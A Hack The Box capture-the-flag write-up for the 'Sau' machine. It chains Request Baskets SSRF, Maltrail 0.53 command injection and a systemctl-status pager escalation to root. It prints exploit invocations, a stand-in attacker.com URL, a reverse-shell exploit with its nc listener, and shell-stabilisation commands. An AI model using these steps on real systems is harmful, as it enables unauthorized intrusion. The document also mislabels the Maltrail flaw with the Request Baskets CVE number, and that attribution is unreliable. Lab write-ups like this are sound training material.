---
layout: post
title: "Sau — Write-up (EN)"
date: 2026-12-09 12:00:00
description: "A walkthrough of the Sau machine, covering SSRF through Request Baskets, Maltrail exploitation, and a systemd privilege escalation."
tags: [htb, writeup, linux, ssrf, privesc]
categories: [Write-ups]
writeup_id: htb-sau
writeup_platform: Hack The Box
writeup_title: Sau
writeup_language: en
writeup_difficulty: Easy
writeup_image: assets/img/htb-sau-writeups/00-machine-card.png
giscus_comments: true
related_posts: false
---

Author : https://profile.hackthebox.com/profile/019c56c9-a8f8-721d-ad7b-fd7b3dd2f9de?utm_medium=copy_url

Machine_Url : https://app.hackthebox.com/machines/Sau

![Sau machine card](/assets/img/htb-sau-writeups/00-machine-card.png)

once we have the target ip we can start the nmap scan :

![Nmap scan](/assets/img/htb-sau-writeups/01-nmap.png)

what we have :

- we are on a linux host
- the 22 port that run the OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
- the 55555 that run a golang HTTP server
- the 80 port who is filtered

the target service to first inspect for me is on the 55555 port so let's dive in :

the front end server is something like this

![Request Baskets front end](/assets/img/htb-sau-writeups/02-request-baskets.png)

the service that running : request-baskets | Version: 1.2.1 so let's search for potential CVE that affect the target version :

i found this CVE https://github.com/entr0pie/CVE-2023-27163

let's run nuclei for affirmation :

![Nuclei scan](/assets/img/htb-sau-writeups/03-nuclei.png)

nuclei found nothing but let's try to exploit that CVE manually, the POC is here : https://github.com/entr0pie/CVE-2023-27163/blob/main/CVE-2023-27163.sh

the CVE description :

Request-baskets is a web application built to collect and register requests on a specific route, so called basket. When creating it, the user can specify another server to forward the request. The issue here is that the user can specify unintended services, such as network-closed applications.

For example: let's suppose that the server hosts Request-baskets (port 55555) and a Flask web server on port 8000. The Flask is also configured to only interact with localhost. By creating a basket which forwards to `http://localhost:8000`, the attacker can access the before restricted Flask web server.

we noticed with the nmap scan that the 80 port was filtered, that state can be due to a firewall restriction or something like that so let's try to access the 80 port with that vuln :

```bash
wget https://raw.githubusercontent.com/entr0pie/CVE-2023-27163/main/CVE-2023-27163.sh
bash ./CVE-2023-27163.sh https://rbaskets.in/ http://attacker.com/
```

![SSRF exploit result](/assets/img/htb-sau-writeups/04-ssrf-poc.png)

on the target url I have this :

![Maltrail login exposed via SSRF](/assets/img/htb-sau-writeups/05-maltrail-login.png)

on the target url we have a service that run called Maltrail on version 0.53 i think it's a SIEM or something like that

some research on the target version exposes this CVE : CVE-2023-27163, which is an unauthenticated command-injection vulnerability, it can allow remote command execution with the privileges of the Maltrail process on the target host

the POC can be found here : https://github.com/spookier/Maltrail-v0.53-Exploit

## Vulnerability Explanation

In this specific case, the `username` parameter of the login page doesn't properly sanitize the input, allowing an attacker to inject OS commands

The service uses the `subprocess.check_output()` function to execute a shell command that logs the username provided by the user. If an attacker provides a specially crafted username, they can inject arbitrary shell commands that will be executed on the server

In shell scripting, the semicolon `;` is used to separate multiple commands. So, when the attacker provides a username that includes a semicolon, followed by a shell command, the shell treats everything after the semicolon as a separate command. Basically, everything after `;` will run anyway.

## Usage

The script requires three arguments: the IP address where the reverse shell should connect back to (listening IP), the port number on which the reverse shell should connect (listening port) and the URL of the target system

> Script requires curl to be installed

```bash
python3 exploit.py [listening_IP] [listening_PORT] [target_URL]
```

For example:

```bash
python3 exploit.py 1.2.3.4 1337 http://example.com
```

but before starting the exploit we need to start a listener on the attacker machine :

```bash
nc -lvnp 4444
```

once done we can run the exploit :

![Running the exploit](/assets/img/htb-sau-writeups/06-exploit-run.png)

we have the shell

![Reverse shell received](/assets/img/htb-sau-writeups/07-reverse-shell.png)

now let's stabilize the shell we have

before we need to know what version of python is on the target system with

```bash
which python
which python2
which python3
```

![Checking for python3](/assets/img/htb-sau-writeups/08-which-python.png)

we have python3 on the host now the command will be

```bash
python3 -c "import pty ; pty.spawn('/bin/bash')"
```

![Spawning a pty](/assets/img/htb-sau-writeups/09-pty-spawn.png)

we've connected as user puma on the target system

but the stabilization is not finished yet, now we need to hit the `Ctrl + Z` key and after that run `stty raw -echo; fg`

![Stabilized shell](/assets/img/htb-sau-writeups/10-stty-raw.png)

now we have a stable shell

let's found that which user have a shell access to the host

```bash
grep bash /etc/passwd
```

![Accounts with a bash shell](/assets/img/htb-sau-writeups/11-passwd-bash.png)

it's only the root user and our current user puma who have shell access on the host, now let's elevate our privileges to root :

we will for that investigate the sensible file for all the service we exploited

![Home directory of puma](/assets/img/htb-sau-writeups/12-home-puma.png)

for the maltrail i've found :

- two users admin and local who have the same hash, which is changeme!

the root account with that password doesn't work

![Maltrail configuration](/assets/img/htb-sau-writeups/13-maltrail-conf.png)

![su root with changeme fails](/assets/img/htb-sau-writeups/14-su-root-fail.png)

let's check for local permissions

![sudo -l output](/assets/img/htb-sau-writeups/15-sudo-l.png)

our user has the permission to use the root privileges without providing a password on the `/usr/bin/systemctl status` command on the trail.service

let's find the target file and see our permission on it

```bash
find / -name 'trail.service' -type f 2>/dev/null
```

we don't have any useful permissions on the file so nothing useful there (I was planning to inject some things in it if we had something useful on it)

but i found that

## systemctl status vulnerability

A systemd vulnerability in versions before 247 could allow a local user to gain root privileges when `systemctl status` was permitted through certain sudo rules. The risk comes from the `less` pager: under some conditions, it could launch other programs with the elevated privileges of `systemctl`.

### When the issue can occur

- The machine runs an affected systemd version before 247.
- A sudo configuration allows a user to run `systemctl status`.
- The status output is long enough to open in `less`; the pager may then run with root privileges.

![Vulnerable systemd version](/assets/img/htb-sau-writeups/16-systemd-version.png)

our systemd version (245) is vulnerable to this, we've found our root privilege-escalation process

![Root shell obtained](/assets/img/htb-sau-writeups/17-root-shell.png)

we are root !!!!!!!
